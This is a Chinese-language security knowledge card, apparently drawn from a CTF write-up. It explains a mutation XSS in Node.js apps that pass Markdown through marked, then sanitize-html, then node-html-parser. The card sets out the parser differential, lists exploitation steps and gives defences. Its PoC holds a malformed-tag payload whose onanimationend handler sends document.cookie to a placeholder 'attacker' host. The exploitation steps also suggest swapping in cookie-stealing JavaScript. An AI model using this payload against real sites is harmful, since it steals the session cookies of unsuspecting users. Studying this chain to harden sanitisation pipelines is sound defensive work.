---
id: web-generic-xss-marked-sanitize-html-node-html-parser-mxss
title: Marked 清洗后再经 node-html-parser 重解析的 mXSS——畸形标签/控制字符令 sanitize-html 放行的内容在浏览器重新变成可执行 HTML
type: scenario
domain: web
path: web/generic/xss
technique: marked-sanitize-html-node-html-parser-mxss
aliases:
- Marked XSS
- node-html-parser 绕过
- sanitize-html 绕过
- mXSS
- mutation XSS
- jsfuxx
- 二次解析 XSS
tags:
- xss
- mxss
- parser-differential
- node-html-parser
- sanitize-html
- marked
- nodejs
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V839
  verified_at: '2026-11-16T01:53:42+08:00'
  notes: 已对照原文与图20-21核对：/new 路由代码为 marked.parse(content) → sanitizeHtml(html) → nodeHtmlParser.parse(safeHtml)（注释 remove useless <p> wrapper），require 的正是 sanitize-html 与 node-html-parser，链路与卡一致；posix 利用脚本载荷（</header <a><a\t><h<a\x0Bstyle='animation-name:…'onanimationend='fetch(…document.cookie)') 与 jsfuxx fuzz 说明一致。dedup_review 成立：与 beautifulsoup find_all 检测绕过、JustHTML/DOMPurify 系列 mXSS 非同链。原文未给组件版本，未设 affected_versions；在比赛 bot 上成功但本机未复跑
---

## 一句话结论

当 Node.js 应用把 Markdown 先经 `marked` 转 HTML、再用 `sanitize-html` 白名单清洗、最后用 `node-html-parser` 再解析（典型目的是去掉 `<p>` 包裹）并重新输出时，攻击者可用畸形标签与控制字符构造内容：`sanitize-html` 判定安全，但 `node-html-parser` 的解析/重序列化改变了标签结构，浏览器按 HTML5 容错规则重新解析最终字符串时生成带 `onanimationend` 等事件处理器的元素，形成 mutation XSS。

## 原理

- **清洗后再解析会引入二次解释**：`sanitize-html` 只对输入字符串做一次白名单过滤；应用随后用 `node-html-parser` 解析 `safeHtml` 以删除 `<p>` 包装，再把结果（字符串或序列化 DOM）输出到页面。若两个解析器对畸形 HTML 的理解不同，最终交给浏览器的字符串可能不再是清洗器检查过的那份「安全 HTML」，这就是 mXSS（mutation XSS）。
- **node-html-parser 的容错与浏览器不同**：它不是完整的 HTML5 解析器，对未闭合标签、标签名内混入 `<`/`\t`/`\x0B` 等控制字符、重复 `<a>` 等畸形结构的节点划分与序列化结果与浏览器不一致；浏览器随后会用 HTML5 算法重新构建 DOM，把攻击者属性（如 `style` 与 `onanimationend`）挂到可执行元素上。
- **原文 payload 的构成**：`</header <a><a\t><h<a\x0Bstyle='animation-name:spinner-donut-anim'onanimationend='fetch(`...${document.cookie}`)'>`。畸形闭合/标签名中的控制字符让 `node-html-parser` 解析出与浏览器不同的结构；`animation-name` 触发动画结束后执行 `onanimationend` 中的 fetch，把 Cookie 外带到攻击者域名。
- **为什么能过 sanitize-html**：在 sanitize-html 看来，输入中没有被白名单禁止的完整危险标签/属性组合（或属性位于它认为不合法的结构里被丢弃/保留方式不同）；危险属性是在后续重解析/重序列化后才「拼」出来的，单次清洗无法预见。
- **发现方式**：原文使用 fuzz 工具 jsfuxx 枚举可摧毁 node-html-parser 解析的字符（如 `\t`、`\x0B`、`<` 混入标签名），再迭代到可执行载荷。

## 触发条件

- 应用链路包含「`marked`/其他 Markdown 渲染 → `sanitize-html`（或类似白名单清洗）→ `node-html-parser`（或类似非 HTML5 解析器）重解析/去包裹 → 输出到页面」。
- 最终输出以 `innerHTML` 或模板原样插入 HTML 上下文，且没有在最终输出前再做一次浏览器一致的清洗。
- 浏览器允许内联事件处理器（无严格 CSP 阻止 inline/event handler）。
- 攻击者可提交 Markdown/HTML 内容（笔记、评论、富文本等），并可诱导受害者查看。

## 利用步骤

1. 确认目标技术栈与处理链：检查响应/源码中的 `marked`、`sanitize-html`、`node-html-parser` 依赖，或通过行为测试（Markdown 渲染、`<p>` 被去除等特征）。
2. 构造畸形载荷：用未闭合标签、标签名中插入 `\t`/`\x0B`/`<` 等字符，把 `style='animation-name:...'` 与 `onanimationend='fetch(...)'` 挂在会被浏览器解析成元素的片段上。
3. 提交内容（如 `/new` 的 title/content），保存后在浏览器打开列表页，观察 DevTools Elements 中生成的 DOM 与事件处理器。
4. 用无害弹窗/`console.log` 验证执行；成功后替换为窃取 Cookie 或同源操作的 JS。
5. 若被过滤，使用 jsfuxx 类工具系统枚举目标解析器可被破坏的字符，迭代载荷。

## PoC

原文利用载荷（提交到 note 的 content，标题任意）：

```html
</header <a><a	><h<a\x0Bstyle='animation-name:spinner-donut-anim'onanimationend='fetch(`http://attacker/flag/${document.cookie}`)'
```

说明：其中 `\t` 为制表符、`\x0B` 为垂直制表符；实际提交时按目标编码方式处理。原文未给出完整最终渲染代码，该载荷在比赛中为 0 解题目并成功在 bot 上执行外带 Cookie。

## 变体与关联

- **解析器组合变体**：`sanitize-html` + `htmlparser2`/`cheerio`、`bleach` + `lxml`、`BeautifulSoup` + 浏览器、富文本编辑器自带的二次解析等，只要「清洗后又被非 HTML5 解析器重序列化」都可能产生同类 mXSS。
- **载荷变体**：`<math><mtext><table>...` 等命名空间混淆、`<noscript>`/`<template>` 重解析差异、控制字符插入标签名/属性名、未闭合标签借后续 `>` 闭合。
- **关联卡片**：`web-generic-xss-beautifulsoup-findall-parser-differential-bypass`（服务端解析器与浏览器差异绕过标签检测）、`web-generic-xss-dompurify-mxss-caption-flattening`（DOMPurify mXSS）、`web-generic-xss-justhtml-rawtext-style-serialization-mxss`（rawtext/style 序列化 mXSS）、`web-generic-xss-dompurify-textcontent-innerhtml-reparse`（textContent/innerHTML 重解析）。
- **边界**：在最终输出前用浏览器一致的 HTML5 解析器（如 parse5）再清洗、或直接使用 DOMPurify（浏览器端）可阻断；严格 CSP 可阻止内联事件处理器；不同库版本行为不同，需按目标版本复现。

## 检测与防御

- **架构**：不要在清洗后再次用另一个解析器解析并输出；若必须处理 DOM，使用与浏览器一致的 HTML5 解析器，并在最终序列化后再做一次白名单清洗（sanitize 作为最后一步）。
- **库选择**：使用成熟且持续维护的清洗库（DOMPurify + jsdom/浏览器端），并关注 mXSS 已知绕过；对清洗结果做 round-trip 幂等性测试（parse(sanitize(x)) 后再 sanitize 仍安全）。
- **CSP**：禁止 `unsafe-inline`，使用 nonce/hash 控制脚本源，降低事件处理器执行风险。
- **检测**：审查代码中 `sanitize` 后是否还有 `node-html-parser`/`cheerio`/正则二次处理；对用户内容中标签名含控制字符、畸形闭合、`onanimationend`/`onanimationstart` 等特征告警；浏览器端 DOM 与服务器清洗结果差异监控。
